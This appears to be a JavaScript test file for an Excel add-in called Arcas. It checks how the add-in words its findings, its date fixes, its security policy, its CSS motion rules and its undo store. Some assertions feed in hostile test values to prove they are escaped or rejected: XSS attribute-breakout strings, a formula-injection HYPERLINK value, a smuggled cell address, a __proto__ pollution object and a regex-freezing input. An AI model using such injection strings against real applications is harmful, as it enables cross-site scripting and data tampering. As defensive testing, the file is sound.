  'Units (column E) is 900, above its usual limit of 50 (likely 90)\nUnits sold 5 does not add up: Units (column C) + Units (column E) = 4\nItem "Units" looks like a misspelling of "Unit"');
assert.equal(plainReason("Blank cell in column Units.1, which is otherwise filled", tg.names), "Blank cell in column Units (column E), which is otherwise filled");
assert.deepEqual(tableFromGrid([["A", "B"], [1, 2]], null, 0, 0).names, {}, "no repeated header: nothing renamed");

// L2: flagged rows worst first, clean rows out, data-row index kept
assert.deepEqual(flaggedRows([{ severity: null, magnitude: 0 }, { severity: "Low", magnitude: 2 }, { severity: "High", magnitude: 9 }]).map((r) => r.i), [2, 1]);

// reasons in plain words: no "weird limit", no vote count, a limit clause stays whole
assert.equal(plainReason("Flagged by 2 of 3: Units weird limit is 0; this is -5"), "Units is -5, below its usual limit of 0");
assert.equal(plainReason("fare amount weird limit is 35; this is 52 (likely 5.2); Duplicate of row 7"),
  "fare amount is 52, above its usual limit of 35 (likely 5.2)\nDuplicate of row 7");
// AH-149: each reason on its own line in the list and on the card; inside a sentence, a semicolon
assert.equal(plainReason("A is 1; B is 2", {}, "; "), "A is 1; B is 2");
assert.equal(plainReason("Flagged by 1 of 3: Unusual combination of values, mainly tolls; Units is unusual relative to its local trend near 2026-01-26 00:00:00"),
  "Unusual mix of values, mostly in tolls\nUnits breaks its usual pattern near 2026-01-26");
assert.equal(plainReason(""), "");
// AH-228 P-31: the footer says the version in plain words ("Engine dev 843936a (2026-11-25)" was a developer's line)
assert.equal(versionSaid("v0.1.123 (2026-11-03)"), "Version 0.1.123 (3 Nov 2026)");
assert.equal(versionSaid("1.0.10 (2026-11-25)"), "Version 1.0.10 (25 Nov 2026)");
assert.equal(versionSaid("dev 843936a (2026-11-25)"), "Test version (25 Nov 2026)");
assert.equal(versionSaid("dev"), "Test version");
assert.equal(versionSaid(undefined), "An old version: update Arcas");
// AH-228 P-11: the series check gives both words for one jump; said twice it read as two problems. Only the plainer one
assert.equal(plainReason("Units is unusual relative to its local trend near 2026-01-26 00:00:00; Units jumped sharply near 2026-01-26 00:00:00; Units weird limit is 105; this is 9999"),
  "Units jumped sharply near 2026-01-26\nUnits is 9999, above its usual limit of 105");
assert.equal(plainReason("Units is unusual relative to its local trend near 2026-01-26; Price jumped sharply near 2026-01-26"),
  "Units breaks its usual pattern near 2026-01-26\nPrice jumped sharply near 2026-01-26", "another column's jump keeps both");
assert.equal(esc('x" autofocus onfocus="alert(1)'), "x&quot; autofocus onfocus=&quot;alert(1)", "a sheet header can't break out of an attribute");
assert.equal(esc("<b>'&"), "&lt;b&gt;&#39;&amp;");
assert.equal(plainReason("Flagged by 3 of 3: Units weird limit is 105; this is 9999; Units jumped sharply near 2026-01-26 00:00:00"),
  "Units is 9999, above its usual limit of 105\nUnits jumped sharply near 2026-01-26", "the ; after the value is a separator, not part of it");
assert.deepEqual(issuesOf("Flagged by 1 of 3: Units weird limit is 105; this is 9999 (likely 99.99); Duplicate of row 7").map((x) => x.text),
  ["Units weird limit is 105; this is 9999 (likely 99.99)", "Duplicate of row 7"], "limit clause kept whole");
assert.deepEqual(issuesOf(""), []);
assert.deepEqual(flaggedRows([{ severity: "Noted", magnitude: 5 }, { severity: "Low", magnitude: 2 }]).map((r) => r.i), [1], "Noted rows aren't listed");

// Batch 1: header names never collide (same rule as the engine); the limits editor only shows numbers
assert.deepEqual(tableFromGrid([["Dept", "Dept", "Dept.1"], ["a", "b", "c"]], null, 0, 0).columns, ["Dept", "Dept.1", "Dept.1.1"]);
assert.deepEqual(tableFromGrid([["Name", "Name", "Name"], ["a", "b", "c"]], null, 0, 0).columns, ["Name", "Name.1", "Name.2"]);
assert.deepEqual([asNumber(5), asNumber("2.5"), asNumber(null), asNumber(""), asNumber('1" onfocus="alert(1)'), asNumber(Infinity), asNumber(undefined)], [5, 2.5, "", "", "", "", ""]);

assert.equal(cutNote([250001, 1048576]), "Too large to scan at once: checked down to row 250,001 of 1,048,576. Rows below 250,001 were not checked.");

// Batch 3: text cells are never overwritten; placeholders and text get a plain-English note
const ph = recommendFix(["Pay", "Amt"], [["ERROR", 5], ["Card", 6]], 0, {}, 'Placeholder "ERROR" in column Pay', 0, 0, null, null);
assert.ok(ph.explanation.includes('Pay says "ERROR": a value of the column\'s own (a status, a log level) or a stand-in for a missing one') && !ph.changes.length);
const tx = recommendFix(["When"], [["UNKNOWN"]], 0, {}, 'Text "UNKNOWN" in date column When', 0, 0, null, null);
assert.ok(tx.explanation.includes("where a date belongs. Retype it as a date"));
// AH-75: a code that lost its leading zeros is explained, never padded (a card never writes into an ID column)
const lz = recommendFix(["PostalCode"], [["2134"], ["02134"]], 0, {}, 'PostalCode "2134" is 4 digits where the column writes 5: did it lose its leading zero?', 0, 0, null, null);
assert.ok(!lz.changes.length && lz.explanation.includes("format the column as Text and retype the code"), lz.explanation);
// AH-76, AH-383: a date with a day past 12 can be only one date, so the card writes it; one that could be two is explained, never retyped
const df = recommendFix(["HireDate"], [["31/12/2023"]], 0, {}, 'HireDate "31/12/2023" is written day-first where the column writes YYYY-MM-DD (read as 2023-12-31)', 0, 0, null, null);
assert.ok(df.changes.length === 1 && df.changes[0].new === "2023-12-31" && df.explanation.includes("written day-first"), df.explanation);
const mf = recommendFix(["HireDate"], [["12/31/2023"]], 0, {}, 'HireDate "12/31/2023" is written month-first where the column writes YYYY-MM-DD (read as 2023-12-31)', 0, 0, null, null);
assert.ok(mf.changes[0]?.new === "2023-12-31" && mf.explanation.includes("written month-first") && !mf.explanation.includes("day-first"), mf.explanation);
// AH-437: a two-digit year could be the first part, and a time would be lost: asked, naming the readings, never retyped
const yy = recommendFix(["HireDate"], [["24/08/31"]], 0, {}, 'HireDate "24/08/31" is written day-first where the column writes YYYY-MM-DD (read as 2031-08-24)', 0, 0, null, null);
assert.ok(!yy.changes.length && yy.explanation.includes("it reads two ways: 2031-08-24 (day-first) or 2024-08-31 (year first)?"), yy.explanation);
const tm = recommendFix(["HireDate"], [["13/8/2024 10:30"]], 0, {}, 'HireDate "13/8/2024 10:30" is written day-first where the column writes YYYY-MM-DD (read as 2024-08-13)', 0, 0, null, null);
assert.ok(!tm.changes.length && tm.explanation.includes("with a time, 10:30"), tm.explanation);
const d1 = recommendFix(["HireDate"], [["31.8.2023"]], 0, {}, 'HireDate "31.8.2023" is written day-first where the column writes YYYY-MM-DD (read as 2023-08-31)', 0, 0, null, null);
assert.ok(d1.changes[0]?.new === "2023-08-31", d1.explanation);
const amb = recommendFix(["HireDate"], [["03/04/2024"]], 0, {}, 'HireDate "03/04/2024" is written with the year last where the column writes YYYY-MM-DD: it could be 2024-04-03 or 2024-03-04', 0, 0, null, null);
assert.ok(!amb.changes.length, amb.explanation);
const other = recommendFix(["HireDate"], [["5 Jan 24"]], 0, {}, 'HireDate "5 Jan 24" is written in another form where the column writes YYYY-MM-DD (read as 2024-01-05)', 0, 0, null, null);
assert.ok(!other.changes.length && !other.explanation.includes("Retype it as the date"), other.explanation);
const sr = recommendFix(["HireDate"], [[45292]], 0, {}, "HireDate 45292 is a number in a column of dates (an Excel date serial for 2024-01-01?)", 0, 0, null, null);
assert.ok(!sr.changes.length && sr.explanation.includes("if 2024-01-01 is the right day, format the cell as a date"), sr.explanation);
const money = recommendFix(["Price"], [["$1,000,000.00"], ["$1,200.00"]], 0, { Price: [900, 1500, 500, 2000] },
  "Flagged by 1 of 3: Price weird limit is 2000; this is 1000000", 0, 0, null, null);
assert.ok(!money.changes.length && money.explanation.startsWith("Price is 1000000, past its limit of 2000."), money.explanation);

// Final re-attack: a crafted reason can't freeze the pane
const evil = "Flagged by 1 of 3: " + " weird limit is a".repeat(2000) + "; this is 5";
let t0 = Date.now();
recommendFix(["Amt"], [[evil]], 0, {}, evil, 0, 0, null, null);
assert.ok(Date.now() - t0 < 500, `recommendFix took ${Date.now() - t0}ms on a crafted reason`);

const both = recommendFix(["Amt", "Price"], [["$1,000,000.00", 1000], ["$1,200.00", 10]], 0, { Price: [5, 20, 0, 50] },
  "Flagged by 2 of 3: Amt weird limit is 2000; this is 1000000; Price weird limit is 50; this is 1000", 0, 0, null, null);
assert.ok(both.explanation.includes("Amt is 1000000, past its limit of 2000") && both.explanation.includes("Price is 1000, past its limit of 50") &&
  both.changes.length === 0 && !both.explanation.includes("null"), both.explanation); // no typo behind either: advice for both, nothing written
const note = recommendFix(["Name", "Notes"], [["a", ""], ["b", "x"]], 0, {}, "Blank cell in column Notes, which is otherwise filled", 0, 0, null, null);
assert.ok(note.explanation.startsWith("Notes is blank where the rest of the column is filled"), note.explanation);

// AH-40: only the cells a row's reasons name are coloured; an engine that names none colours the row
assert.deepEqual(spots({ cells: ["Units", "Total"] }, ["Date", "Region", "Units", "Total"]), [2, 3]);
assert.deepEqual(spots({ cells: ["Gone"] }, ["A", "B"]), [0, 1], "a name the table no longer has: the whole row");
assert.deepEqual(spots({}, ["A", "B"]), [0, 1]);
// our colors are never Excel's own Bad / Neutral / Note fills, so a reopened pane never clears a cell the user styled
assert.ok(Object.values(COLOR).every((c) => !OLD_COLOR.includes(c)) && OLD_COLOR.length === 3);
// AH-150: the fills kept under highlights come from the workbook, which a crafted .xlsx can fill with anything: only A1
// cells and #RRGGBB fills (or none) go back into a cell, at most KEPT of them
assert.deepEqual({ ...asHighlights({ sheet: "S", cells: { C11: "#00B050", D2: null, "A1:B2": "#000000", E3: "red", F4: 1, Sheet2: "#000000" } }).cells }, { C11: "#00B050", D2: null });
for (const v of [null, "x", [], { sheet: 1, cells: {} }, { sheet: "S" }]) assert.equal(asHighlights(v), null);
assert.equal(Object.keys(asHighlights({ sheet: "S", cells: Object.fromEntries(Array.from({ length: KEPT + 5 }, (_, k) => [`A${k + 1}`, null])) }).cells).length, KEPT);
// AH-48: the note for many repeated rows gets its own advice, never "the values are just unusual together"
assert.match(recommendFix(["hotel", "adr"], [["City", 90]], 0, {}, "600 of 3000 rows repeat an earlier row exactly, all through the sheet: the first is this one, a copy of row 5", 0, 0).explanation,
  /^600 of 3000 rows repeat an earlier row exactly, all through the sheet: the first is this one, a copy of row 5: this many, spread out, are usually separate real records/);
// AH-49: amounts compared across groups are named like the other checks, and sorted by their relative width
assert.equal(fairnessNote({ protected: { Sex: "demographic" }, tests: [even("flag"), even("amount")] }),
  `${FAIR}Sex to pick which rows look wrong. Flagged rows and amounts come out about the same in each group.`);
assert.deepEqual(fairnessTests({ tests: [{ verdict: "even", measure: "amount", groups: { a: [50, 50000], b: [50, 49000] } },
  { verdict: "even", measure: "outcome", groups: { a: [50, 0.2], b: [50, 0.4] } }] }).map((t) => t.measure), ["outcome", "amount"]);
// AH-32: a rare ERROR may be a log level; its card never calls it only a stand-in
assert.match(recommendFix(["Time", "Level"], [["x", "ERROR"]], 0, {}, 'Placeholder "ERROR" in column Level', 0, 0).explanation, /a value of the column's own \(a status, a log level\) or a stand-in/);
assert.match(recommendFix(["Id", "Stage"], [["x", "TBD"]], 0, {}, 'Placeholder "TBD" in column Stage', 0, 0).explanation, /^Stage says "TBD", a stand-in for a missing value/);
// AH-46: the note for a sorted table's blank tail gets its own advice, never "the values are just unusual together"
assert.match(recommendFix(["Name", "APPEARANCES"], [["Hulk", ""]], 0, {}, "APPEARANCES is blank in 130 of 2000 rows, all at the end of the table, which is sorted by APPEARANCES", 0, 0).explanation,
  /^APPEARANCES is blank in 130 of 2000 rows, all at the end of the table, which is sorted by APPEARANCES: sorting puts blank cells last/);
// AH-94: the scan skeleton is one still block in the page, never built per scan (e2e counts nodes over 30 scans), and
// its rows are made of the very classes a list row is (components/row-item.js), so each bar sits where text lands
const html = file("taskpane.html");
const skel = /<section id="scan-skeleton" aria-hidden="true">([\s\S]*?)<\/section>/.exec(html)?.[1] || "";
const skRows = skel.split('<div class="row-box">').slice(1);
assert.equal(skRows.length, 5, "the scan skeleton has 5 list rows");
const rowClasses = [...file("components/row-item.js").matchAll(/class="([a-z-]+)"/g)].map((m) => m[1]);
assert.deepEqual([...new Set(rowClasses)].sort(), ["row-head", "row-why", "sev", "swatch"]);
for (const r of skRows) for (const c of rowClasses) assert.ok(r.includes(`class="${c}"`), `a skeleton row lacks .${c}`);
assert.ok(/class="summary"/.test(skel) && /class="legend"/.test(skel) && /class="flagged-list"/.test(skel) && !/\bid=/.test(skel), "the skeleton: summary, legend, list, and no id a test or script could mistake for the real one");
// AH-157: while a row opens, its card's fix area is the same still bars, never an empty held box: one static block in the
// page with no id, shown by an attribute on the card (pages/fix.js)
const fixSk = /<div class="fix-sk" aria-hidden="true">([\s\S]*?)<\/div>/.exec(html)?.[1] || "";
assert.ok((fixSk.match(/class="sk-bar /g) || []).length >= 2 && !/\bid=/.test(fixSk) && /<div class="fix-body">\s*<div class="fix-sk"/.test(html),
  "the fix card's skeleton: still bars at the top of its fix area, no id");
// AH-157: the last check's line sits under the empty state's heading, never before it (#empty-state p:first-child)
// AH-228 P-34: and it never repeats the button above it ("Click Find problems to check the sheet that is open.")
assert.ok(/<section id="empty-state"[^>]*>\s*<p>Arcas looks for mistakes in the sheet that is open and lists what it finds\.<\/p>\s*<p id="last-scan" hidden><\/p>/.test(html), "the empty state's heading stays first, the last check under it");
assert.ok(/toggleAttribute\("data-opening"/.test(file("pages/fix.js")), "a row's card shows its skeleton by data-opening while it opens");
assert.ok(!/\bstyle=|<style/.test(html), "the pane CSP refuses inline styles");
// AH-268: a static host sends no headers of ours, so the page carries its own policy: nothing but its own files, office.js
// and a worker of its own (the worker takes its own policy from its own response, so the page asks for no wasm). No 'unsafe-inline', no 'unsafe-eval', no wildcard. A meta cannot say
// frame-ancestors (docs/security/SECURITY-LESSONS.md). The PC's engine still sends its stricter header: both apply
{
  const meta = /<meta http-equiv="Content-Security-Policy" content="([^"]*)">/.exec(html)?.[1];
  assert.equal(meta, "default-src 'self'; script-src 'self' https://appsforoffice.microsoft.com; worker-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'none'; form-action 'none'",
    "the pane's own Content-Security-Policy, as a meta in the head");
  assert.ok(!/unsafe|\*|data:|blob:|frame-ancestors/.test(meta), "the pane's policy has no unsafe keyword, wildcard, data, blob or frame-ancestors");
  const policyAt = html.indexOf("Content-Security-Policy"), scriptAt = html.search(/<script/);
  assert.ok(policyAt < scriptAt, "the policy comes before any script");
}
// AH-268: the engine in the page is a dedicated worker of the pane's own file, asked by message and nothing else
{
  const api = file("services/api.js");
  assert.ok(api.includes('new Worker(new URL("../engine/worker.js", import.meta.url), { type: "module" })'), "the pane starts its engine as a dedicated module worker of its own file");
  for (const f of readdirSync(new URL(".", import.meta.url), { recursive: true }).filter((f) => f.endsWith(".js") && !f.endsWith("selfcheck.js") && !f.includes("web-engine")))
    assert.ok(!/SharedWorker|serviceWorker|BroadcastChannel|indexedDB|document\.cookie|navigator\.sendBeacon|XMLHttpRequest|WebSocket/.test(file(f)), `${f}: no shared worker, service worker, database, cookie, beacon or socket`);
}
// the entrance is unhurried (John: "it seems like I'm rushing the user") and still at rest well inside launch's 2 s
const motion = file("components/motion.js");
const [, DUR, STEP, MAX_DELAY] = /const DUR = (\d+), STEP = (\d+), MAX_DELAY = (\d+);/.exec(motion).map(Number);
assert.ok(DUR >= 900 && STEP >= 100 && MAX_DELAY + DUR <= 1600, `entrance ${DUR}/${STEP}/${MAX_DELAY} ms`);
// every new movement has its reduced-motion twin
const css = file("styles/components.css");
const calmCss = css.slice(css.lastIndexOf("@media (prefers-reduced-motion: reduce)"));
for (const sel of [".flagged-list button::before", ".flagged-list button:is(:hover, :focus-visible):not(:disabled)", "#scan-skeleton::after", ".fix-sk::after", ".tick::after", "::view-transition-group(*)", "#status::before"])
  assert.ok(calmCss.includes(sel), `no reduced-motion rule for ${sel}`);
assert.ok(/function turnDone\([^)]*\) \{\s*if \(still\(\)/.test(motion), "AH-184: a row turning Fixed skips reduced motion");
// AH-184: Windows High Contrast repaints a background in the page's own colour: the finish line keeps the text colour
assert.ok(css.slice(css.lastIndexOf("@media (forced-colors: active)")).includes("#status::before { forced-color-adjust: none; background: CanvasText; }"), "the finish line stays drawn under High Contrast");
assert.ok(/turnIn\(el, y = null\) \{\s*if \(!el \|\| still\(\)/.test(motion) && /fadeIn\(el\) \{\s*if \(!el \|\| still\(\)/.test(motion), "the page turn and the fade skip reduced motion");
assert.ok(/function morph\([^)]*\) \{\s*if \(!from \|\| still\(\)/.test(motion) && /function stagger\([^)]*\) \{\s*if \(still\(\)\)/.test(motion) && /function countUp\([^)]*\) \{\s*if \(still\(\)\)/.test(motion), "the morph, the rows' arrival and the count skip reduced motion");
// AH-149: every movement is finite. The scan skeleton's light and the progress sliver ran forever ("infinite") while a
// scan ran; each now has a count of its own
const globalCss = file("styles/global.css");
for (const [f, src] of [["styles/components.css", css], ["styles/global.css", globalCss]])
  assert.ok(!/\binfinite\b/.test(src), `${f}: an animation that never ends`);
assert.ok(!/iterations:\s*Infinity/.test(motion), "components/motion.js: an animation that never ends");
// AH-285: a fold a person presses grows out of its summary and its lines arrive one after another (the website's menu); a
// fold the pane opens itself, and any fold under reduced motion, shows its final state at once. So the movement is made by
// a click on a summary alone (a script setting .open never clicks), skipped under reduced motion, and the plus is drawn so
// its upright can shrink by transform instead of vanishing
{
  assert.ok(/details\[open\] > summary::before \{[^}]*transform: scaleY\(0\)/.test(css), "AH-285: an open fold's plus has lost its upright by scaleY, in every motion setting, nested folds too (the end pose reaches every summary the upright is drawn on)");
  assert.ok(/@media \(forced-colors: active\) \{[^@]*details\.more summary::before, details\.more summary::after \{ forced-color-adjust: none; color: LinkText; background-image: linear-gradient\(currentColor/.test(css), "AH-285: under High Contrast the plus keeps both its bars drawn");
  const folds = /export function initFolds\(\) \{([\s\S]*?)\n\}\n/.exec(motion)?.[1] ?? "";
  assert.ok(/addEventListener\("click"/.test(folds) && /e\.defaultPrevented/.test(folds) && /closest\??\.?\("summary"\)/.test(folds) && /still\(\)/.test(folds) && /\.animate\(/.test(folds), "AH-285: a press on a summary starts the fold's movement, never under reduced motion");
  assert.ok(!/\b(height|width|margin|padding|top|left)\b\s*:/.test(folds), "AH-285: a fold's lines move by transform and opacity only");
  assert.ok(/initFolds\(\)/.test(motion.slice(motion.indexOf("export function initMotion"))), "AH-285: the pane starts the folds' movement");
}

// AH-110: Office's and the browser's own words never reach the screen ("Something went wrong:
// InvalidOperationInCellEditMode", "Cannot read properties of undefined (reading 'values')"). The engine's and the network's
// sentences are ours (services/api.js builds them) and are said as they are; Excel's codes get a sentence each; anything
// else one plain sentence with no internal word in it
{
  const { plainError, ours } = await import("./utils/errors.js");
  const quiet = console.error;
  console.error = () => {}; // plainError logs the detail for a person debugging: not this check's output
  try {
    // AH-228 P-24 (was "Something went wrong: Arcas has stopped."): our own sentence alone, its first letter a capital
    assert.equal(plainError(ours("Arcas has stopped.")), "Arcas has stopped.");
    assert.equal(plainError(ours("the checker took over 300 seconds. Try again.")), "The checker took over 300 seconds. Try again.");
    assert.ok(plainError(new Error("x")).startsWith("Something went wrong. "), "not ours: still one plain sentence");
    assert.equal(plainError(ours("Arcas has stopped."), "Accept failed"), "Accept failed: Arcas has stopped.");
    assert.equal(plainError(Object.assign(new Error("InvalidOperationInCellEditMode"), { code: "InvalidOperationInCellEditMode" })),
      "Excel is busy editing a cell. Press Enter or Esc, then try again.");
    assert.match(plainError(Object.assign(new Error("ItemNotFound"), { code: "ItemNotFound" })), /^The sheet or cells this was about are gone\b.*Find problems/);
    for (const e of [new TypeError("Cannot read properties of undefined (reading 'values')"), new Error("GeneralException"), "x", null,
      Object.assign(new Error("AccessDenied"), { code: "AccessDenied" })]) {
      const said = plainError(e, "Undo failed");
      assert.ok(said.startsWith("Undo failed. ") && !/TypeError|undefined|properties|values|Exception|AccessDenied|null/.test(said), said);
    }
  } finally {
    console.error = quiet;
  }
}

// AH-118: Accept's Undo is kept in the workbook like auto-fix's, so a reload no longer loses the old values. A crafted
// workbook can carry anything under the key: only plain values into plain A1 cells, never a formula, capped
{
  const { asUndos, keepUndo, dropUndo, undoRecord, MAX_UNDOS, MAX_CHARS } = await import("./features/undo-store.js");
  const rec = { sheet: "S", code: "a1.0", before: "b2.0", was: null, cells: [["C11", -5, "General", "5", 5]] };
  assert.deepEqual(asUndos([rec]).map((r) => ({ ...r })), [rec]);
  assert.equal(Object.getPrototypeOf(asUndos([rec])[0]), null, "null-prototype records");
  const bad = JSON.parse('[{"sheet":"S","code":"a1.0","before":"b.0","was":null,"cells":[["C11","=HYPERLINK(\\"x\\")","General","1",1]]},' +
    '{"sheet":"S","code":"a1.0","before":"b.0","was":null,"cells":[["C11; D1",1,"General","1",1]]},' +
    '{"sheet":"S","code":"<img>","before":"b.0","was":null,"cells":[["C11",1,"General","1",1]]},' +
    '{"sheet":"S","code":"a1.0","before":"b.0","was":"admin","cells":[["C11",1,"General","1",1]]},' +
    '{"sheet":"S","code":"a1.0","before":"b.0","was":null,"cells":[["C11",{"x":1},"General","1",1]]},' +
    '{"sheet":"S","code":"a1.0","before":"b.0","was":null,"cells":[]},{"__proto__":{"polluted":1}}, 5, "x"]');
  assert.deepEqual(asUndos(bad), [], "a formula, a crafted address or code, an unknown word, an object or an empty record never survives");
  assert.equal(({}).polluted, undefined);
  for (const junk of [null, "x", 5, {}, { a: 1 }]) assert.deepEqual(asUndos(junk), []);
  let u = keepUndo([], rec);
  u = keepUndo(u, { ...rec, cells: [["C11", -6, "General", "6", 6]] });
  assert.equal(u.length, 1, "the same row kept again replaces its record");
  assert.equal(u[0].cells[0][1], -6);
  assert.deepEqual(dropUndo(u, "S", "a1.0"), []);
  assert.equal(keepUndo([], { ...rec, cells: [["C11", "x".repeat(MAX_CHARS), "General", "5", 5]] }).length, 0, "a record too big to keep is left out");
  let many = [];
  for (let k = 0; k <= MAX_UNDOS; k++) many = keepUndo(many, { ...rec, code: `r${k}.0` });
  assert.equal(many.length, MAX_UNDOS);
  assert.equal(many[0].code, "r1.0", "the oldest goes first");
  // the pane's own Undo record -> what the workbook keeps: never a formula's old value (only memory keeps those)
  const mem = { sheet: "S", code: "a1.0", before: "b2.0", was: "dismissed", changes: [{ cell: "C11", new: "5" }], after: [5],
    writes: [{ cell: "C11", value: -5, format: "General" }] };
  assert.deepEqual({ ...undoRecord(mem) }, { sheet: "S", code: "a1.0", before: "b2.0", was: "dismissed", cells: [["C11", -5, "General", "5", 5]] });
  assert.equal(undoRecord({ ...mem, writes: [{ cell: "C11", value: "=B11*2", format: "General" }] }), null);
}

// AH-117: no negative letter-spacing (John: "negative kerning", a generated page's look) in any pane stylesheet, and no
// small label over a heading that the heading already says (support.html's "Answers" over "Common questions")
const sheetsCss = [["styles/global.css", globalCss], ["styles/components.css", css], ["legal.css", file("legal.css")]];
for (const [f, src] of sheetsCss) {
  const neg = /letter-spacing\s*:\s*-[^;}]*/.exec(src);
  assert.ok(!neg, `${f}: "${neg?.[0]}" - letter-spacing is normal or wider, never negative`);
  assert.ok(!/\.(kicker|eyebrow)\b/.test(src), `${f}: an eyebrow class is styled`);
}
for (const f of readdirSync(new URL(".", import.meta.url)).filter((f) => f.endsWith(".html")))
  assert.ok(!/class="[^"]*\b(kicker|eyebrow)\b/.test(file(f)), `${f}: an eyebrow label above a heading`);

// AH-120: every kind of button shows it was pressed (only the slider's thumb did). Each class a pane <button> or a page's
// button link wears, the list's row buttons and every details summary have an :active rule
{
  const allCss = sheetsCss.map(([, src]) => src).join("\n");
  const pressed = [...allCss.matchAll(/[^{}]*:active[^{}]*\{/g)].map((m) => m[0]);
  const classes = new Set();
  for (const f of ["taskpane.html", "privacy.html", "support.html"]) {
    const src = file(f);
    for (const [, c] of src.matchAll(/<button\b[^>]*\bclass="([^"]+)"/g)) c.split(/\s+/).forEach((x) => classes.add(x));
    for (const [, c] of src.matchAll(/<a\b[^>]*\bclass="(btn[^"]*)"/g)) c.split(/\s+/).forEach((x) => classes.add(x));
  }
  classes.delete("btn"); // the shared frame: its colours live on btn-red / btn-line
  for (const c of [...classes].map((x) => "." + x).concat([".flagged-list button", "#pane-footer .pf-links a"]))
    assert.ok(pressed.some((s) => s.includes(c)), `no :active rule for ${c}: a press shows nothing`);
  // AH-157: a text link shows its press too (a thicker line), in the pane and on its Privacy and Support pages
  for (const [f, src] of sheetsCss.filter(([f]) => f !== "styles/components.css"))
    assert.ok([...src.matchAll(/(^|\})\s*([^{}]*:active)\s*\{/g)].some((m) => m[2].trim() === "a:active"), `${f}: no :active rule for a text link`);
  for (const [f, src] of sheetsCss) if (/summary\s*\{/.test(src))
    assert.ok([...src.matchAll(/[^{}]*:active[^{}]*\{/g)].some((m) => m[0].includes("summary")), `${f}: no :active rule for summary`);
}

// AH-193, the unslop pass (the website's rules on the pane): only transform and opacity ever move (M1): the progress
// bar grew by its width and a button's hover crossfaded its colours, where the site draws a hover across by a scaleX
// layer (M44); decorative hairlines are gold, frames navy (B3); a link is underlined in gold and the main button has no
// tracking of its own, as on the site (P21); the pane opens on its own header and skeleton, its font preloaded (B12)
{
  for (const [f, src] of sheetsCss.filter(([f]) => f.startsWith("styles/")))
    for (const [, v] of src.matchAll(/(?<![-\w])transition\s*:\s*([^;}]+)/g))
      for (const part of v.split(","))
        assert.ok(/^(transform|opacity|none)\b/.test(part.trim()), `${f}: "transition: ${v.trim()}" moves something other than transform or opacity`);
  const g = sheetsCss.find(([f]) => f === "styles/global.css")[1];
  assert.ok(/^h2::before \{[^}]*background: var\(--gold\);/m.test(g), "the hairline over a heading is drawn in gold");
  assert.ok(/\.primary::before, \.secondary::before \{[^}]*transform: scaleX\(0\)/.test(g) && /\.secondary::before \{[^}]*mix-blend-mode: difference/.test(g),
    "a button's hover is a layer drawn across by scaleX, as the website's");
  for (const [f, src] of sheetsCss) {
    for (const [rule] of src.matchAll(/[^{}]*\{[^}]*text-decoration-color\s*:\s*var\(--wine\)/g)) // a fix's new value keeps the wine (B2)
      assert.ok(rule.trim().startsWith(".fix-changes .new {"), `${f}: a link underlined in wine (the site's are gold) - ${rule.trim().slice(0, 60)}`);
    for (const [m] of src.matchAll(/letter-spacing\s*:\s*[^;}]+/g)) assert.ok(/var\(--track\)/.test(m), `${f}: "${m}" - only a table's column heads are tracked`);
  }
  assert.ok(/<link rel="preload" href="assets\/plus-jakarta-sans\.woff2" as="font" type="font\/woff2" crossorigin>/.test(html), "the pane's font is preloaded");
  assert.ok(/<p id="sideload-msg" class="pad" hidden>/.test(html) && /<main id="app-body">/.test(html), "the pane opens on its header and skeleton, never on \"Open this inside Excel.\"");
}

// AH-135, a usability review for a person with few computer skills: the pane's words say what to do in plain steps. The
// engine down names where the file most people have is; the list says its colours change no value and how they go;
// AI help says first that no one needs it; a fix card says what "the source" is
{
  const flat = (s) => s.replace(/<[^>]+>/g, "").replace(/\s+/g, " ").trim();
  const down = flat(/<section id="server-down"[^>]*>([\s\S]*?)<\/section>/.exec(html)?.[1] || "");
  // AH-228 P-24: it says it is trying again by itself (it asks every 5 s for 2 minutes, app.js), shown only while it does
  assert.equal(down, "Arcas has stopped. Arcas is trying again by itself. Wait half a minute and press Try again. If that doesn't work, open your Downloads folder, double-click Arcas.exe, then press Try again. Try again", "the engine down at start");
  assert.ok(file("services/api.js").includes('throw ours("Arcas has stopped. Wait half a minute and try again. If that doesn\'t work, open your Downloads folder, double-click Arcas.exe, then try again.")'), "the engine down mid-call");
  // AH-228 P-17: the colours are said beside Remove highlights, where the list's hint said them first in 43 words
  assert.ok(html.includes('<p id="list-hint" class="hint">Worst first. Answer each one, or tap a row to see why. You know your data best.</p>'), "the list's hint is its short form");
  assert.ok(html.includes('<button id="clear-highlights" class="secondary">Remove highlights</button>\n        <p id="highlight-hint" class="hint">The cells to check are coloured in your sheet. This changes no values. Remove highlights takes the colour off.</p>'), "the colours are said beside Remove highlights");
  assert.ok(/<summary>AI help \(optional, free\)<\/summary>\s*<p class="hint">Optional\. Arcas finds problems without AI\.<\/p>/.test(html), "AI help does not open by saying it is optional");
  assert.ok(file("features/fix.js").includes("Check it against the original receipt, invoice or report before you click Accept."), "a fix card's check against the source");
}

// AH-175: the pane simpler on first use: the slider, its hint and how it was tested fold under Find problems, closed, the
// summary saying the level
{
  const level = /<details id="strength-box" class="more"[^>]*>\s*<summary>(.*?)<\/summary>([\s\S]*?)<\/details>\s*<\/div>\s*<button id="undo-auto"/.exec(html);
  assert.ok(level && level[1].replace(/<[^>]+>/g, "") === "How hard to look: 5 of 10" && /id="strength-val"/.test(level[1]) && /id="strength"/.test(level[2])
    && /id="strength-hint"/.test(level[2]) && /id="strength-tested"/.test(level[2]) && !/<details id="strength-box"[^>]*\bopen\b/.test(html), "the slider folded, closed, under a summary naming the level");
}
// AH-175: Ask AI folds under a card's fix, closed. What a card says (its status, a failure, the helpline message) stays
// outside the fold, never hidden in it
{
  const ask = /<details id="ai-fold" class="more">\s*<summary>Want a different fix\? Ask AI<\/summary>\s*<div id="ai-box">([\s\S]*?)<\/div>\s*<\/details>\s*<p id="ai-off"/.exec(html);
  assert.ok(ask && ["fix-intent", "fix-tries", "fix-ask", "fix-sends"].every((id) => ask[1].includes(`id="${id}"`)) && !["fix-care", "fix-status", "fix-changes"].some((id) => ask[1].includes(`id="${id}"`)),
    "Ask AI folded on the card, its status, failures and helpline message outside the fold");
}

// AH-180: a student copied 3 series onto 3 tabs and pasted series 2 again on the third. A column counts as a measure only
// with 10+ numbers, 5+ different values, neither rising nor falling all the way (a time axis, an ID) and at most half of
// its numbers formulas (=Series2!B2 is a copy by design). Each edge both ways
{
  const tab = (sheet, cols, calc) => ({ sheet, columns: cols.map((_, j) => `c${j}`), rows: cols[0].map((_, i) => cols.map((c) => c[i])), calc });
  const wave = (k, len = 12) => Array.from({ length: len }, (_, i) => Math.round(100 * Math.sin(i * 1.3 + k)) / 10);
